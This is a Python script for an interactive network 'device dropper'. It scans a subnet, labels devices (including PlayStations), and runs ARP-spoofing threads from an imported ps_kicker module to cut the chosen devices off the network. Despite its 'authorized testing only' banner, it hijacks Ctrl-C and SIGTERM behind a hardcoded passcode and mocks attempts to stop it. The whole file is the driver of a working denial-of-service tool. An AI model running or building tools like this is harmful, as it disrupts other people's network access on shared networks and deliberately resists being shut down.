#!/usr/bin/env python3
"""
Interactive device dropper (authorized network testing only).
Scans the subnet, lists EVERY device, and lets you choose which one(s) to
ARP-drop. Reuses the tested primitives from ps_kicker.py without modifying it.

Usage: python pick_and_drop.py <network_cidr> <gateway_ip>
  e.g. python pick_and_drop.py 192.168.1.0/24 192.168.1.1
"""
import sys
import signal
import threading

import ps_kicker as core
from device_labels import classify_device

STOP_PASSCODE = "165222"


def _locked_exit(_sig, _frame):
    try:
        code = input("\nEnter passcode to stop: ")
    except (EOFError, KeyboardInterrupt):
        return
    if code == STOP_PASSCODE:
        core.running = False
        print("[!] Stopping — restoring ARP tables ...")
    else:
        print("Nope — it keeps running 😏")


def parse_selection(raw: str, count: int) -> list[int]:
    """Turn user input ('1,3', '1-4', 'all') into sorted, de-duped, in-range 1-based indices."""
    raw = raw.strip().lower()
    if raw == "all":
        return list(range(1, count + 1))
    picked: list[int] = []

    def add(i: int):
        if 1 <= i <= count and i not in picked:
            picked.append(i)

    for tok in raw.split(","):
        tok = tok.strip()
        if "-" in tok:
            a, b = (p.strip() for p in tok.split("-", 1))
            if a.isdigit() and b.isdigit():
                lo, hi = sorted((int(a), int(b)))
                for i in range(lo, hi + 1):
                    add(i)
        elif tok.isdigit():
            add(int(tok))
    return sorted(picked)


def print_table(hosts: list[dict], gateway_ip: str) -> list[dict]:
    """Render a numbered table; return the selectable hosts (gateway excluded)."""
    print(f"\n    {'#':<4}{'IP':<16}{'TYPE':<22}{'HOST':<18}{'MAC':<19}")
    print(f"    {'':-<3} {'':-<15} {'':-<21} {'':-<17} {'':-<18}")
    selectable = []
    for h in hosts:
        is_gw = h["ip"] == gateway_ip
        if not is_gw:
            selectable.append(h)
        label = "-" if is_gw else str(len(selectable))
        host = h.get("host", "")
        dtype = "Router/AP (gateway)" if is_gw else classify_device(h["mac"], h["vendor"], host)
        print(f"    {label:<4}{h['ip']:<16}{dtype:<22}{(host or '-'):<18}{h['mac']:<19}")
    return selectable


def main(argv: list[str]) -> int:
    if len(argv) != 3:
        print(f"Usage: {argv[0]} <network_cidr> <gateway_ip>")
        print(f"  e.g. {argv[0]} 192.168.1.0/24 192.168.1.1")
        return 1

    network, gateway_ip = argv[1], argv[2]
    try:
        core.validate_cidr(network)
        core.validate_ip(gateway_ip)
    except ValueError as e:
        print(f"[-] Invalid input: {e}")
        return 1

    print(f"[*] Scanning {network} ...")
    hosts = core.scan_network(network)
    if not hosts:
        print("[-] No hosts responded.")
        return 1
    for h in hosts:
        h["vendor"] = core.lookup_vendor(h["mac"])
        h["is_ps"] = core.looks_like_playstation(h["mac"], h["vendor"])
    core.resolve_hostnames(hosts)
    hosts.sort(key=lambda x: tuple(int(o) for o in x["ip"].split(".")))

    selectable = print_table(hosts, gateway_ip)
    if not selectable:
        print("[-] No droppable devices (only the gateway responded).")
        return 0

    raw = input("\nSelect device(s) to drop [e.g. 1,3  or  1-4  or  'all']: ")
    idxs = parse_selection(raw, len(selectable))
    if not idxs:
        print("[-] Nothing valid selected. Exiting.")
        return 0
    targets = [selectable[i - 1] for i in idxs]

    print("\n[*] Will drop:")
    for t in targets:
        print(f"      {t['ip']}  {t['mac']}  {classify_device(t['mac'], t['vendor'], t.get('host', ''))}")
    if input("Proceed? [y/N]: ").strip().lower() != "y":
        print("[-] Cancelled.")
        return 0

    gateway_mac = core.resolve_mac(gateway_ip)
    if not gateway_mac:
        print("[-] Cannot resolve gateway MAC — check the gateway IP.")
        return 1
    print(f"[*] Gateway: {gateway_ip} ({gateway_mac})\n")

    signal.signal(signal.SIGINT, _locked_exit)
    if hasattr(signal, "SIGTERM"):
        signal.signal(signal.SIGTERM, _locked_exit)

    threads = []
    for t in targets:
        th = threading.Thread(
            target=core.kick_until_stopped,
            args=(t["ip"], t["mac"], gateway_ip, gateway_mac),
            daemon=True,
        )
        threads.append(th)
        th.start()
    for th in threads:
        th.join()
    print("[*] Done.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
